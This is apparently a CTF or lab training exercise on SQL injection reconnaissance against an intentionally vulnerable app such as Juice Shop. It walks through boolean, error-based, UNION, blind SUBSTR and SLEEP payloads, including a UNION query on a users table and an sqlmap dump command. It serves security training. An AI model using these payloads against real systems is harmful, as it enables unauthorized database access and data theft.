✅ Challenge 8 — SQL Injection Recon (Safe & Controlled)

Goal:
Find an endpoint in your lab/CTF (e.g., Juice Shop) that is vulnerable to SQL injection, and use only read-only, non-destructive SQLi techniques to extract a harmless piece of information (such as a challenge string or product name already visible in DB).

🔍 What You’re Looking For

Signs of SQLi vulnerability:

1. Parameters that change results

Example:

?q=apple

?category=1

?id=5

/product/7

2. Input reflected in SQL-like error messages

Look for things like:

SQL syntax error

Unterminated string literal

Unknown column 'test'

3. Boolean behavior changes

If injecting OR '1'='1' changes the number of results, that's a clue.

4. Time delays (only in your lab, small delays)

If SLEEP(3) or equivalent delays the response, the parameter is executed in SQL.

🧪 Step-by-Step Recon (Safe & Non-Destructive)
1. Find a parameter to test

Common candidates:

Search boxes

Product filters

Product detail pages (id=)

Category pages

Login, “forgot password”, or feedback forms

Use Burp Repeater or browser query parameters.

2. Send basic harmless probe payloads

Start with non-destructive boolean payloads:

' OR '1'='1


If the website filters ', try:

") OR ("1"="1


If search results suddenly show more items, that’s a strong indicator.

3. Check for SQL errors

Try:

'
"
)
(
`;


Look for server error responses such as:

SQLITE_ERROR

ER_PARSE_ERROR

syntax near '...'

If the app throws an SQL error → injection confirmed.

4. Perform safe enumeration (only read-only techniques)
Option A: Error-Based (if errors leak info)

Try:

' ORDER BY 1 --
' ORDER BY 2 --
' ORDER BY 3 --


When ORDER BY fails, you know how many columns exist.

Then test column extraction:

' UNION SELECT NULL,NULL,name FROM users --


Only use columns/tables known to contain harmless data, e.g., Juice Shop’s built-in challenge strings.

Option B: Boolean Blind SQLi

Use read-only conditions:

' AND 1=1 --
' AND 1=2 --


Observe differences in response size or result count.

To extract a harmless challenge string in Juice Shop:

' AND SUBSTR((SELECT challenge FROM challenges LIMIT 1),1,1)='a' --


(This is allowed since Juice Shop’s “challenge” column is intentionally exposed for training.)

Option C: Time-Based Blind SQLi

ONLY small sleeps (e.g., 1–2 seconds), strictly inside the lab:

' AND SLEEP(2) --


If the server delays → vulnerable.

Use it to ask yes/no questions about characters of a harmless string.

5. Use sqlmap (optional, with constraints)

Use only the following safe sqlmap flags:

--level=1 or --level=2

--risk=1

--dbs, --tables, --columns, --dump
(only dump non-sensitive tables, like challenges in Juice Shop)

Example:

sqlmap -u "http://lab/search?q=apple" --risk=1 --level=1 --dump -T Challenges


This stays read-only and targets an intentionally safe table.

🧾 Verification Requirements

Your final solution should show:

✔ 1. The vulnerable endpoint

(e.g., /search?q=)

✔ 2. The probe payload that identified SQLi

(e.g., ' OR '1'='1 changed search results)

✔ 3. Evidence of SQL behavior

Error message

Boolean result change

Timing difference

UNION-based extraction

✔ 4. A harmless, non-sensitive value extracted

Juice Shop example:

“Extracted challenge string: ‘What a shame…’ from the Challenges table.”

This confirms you achieved non-destructive SQLi reconnaissance.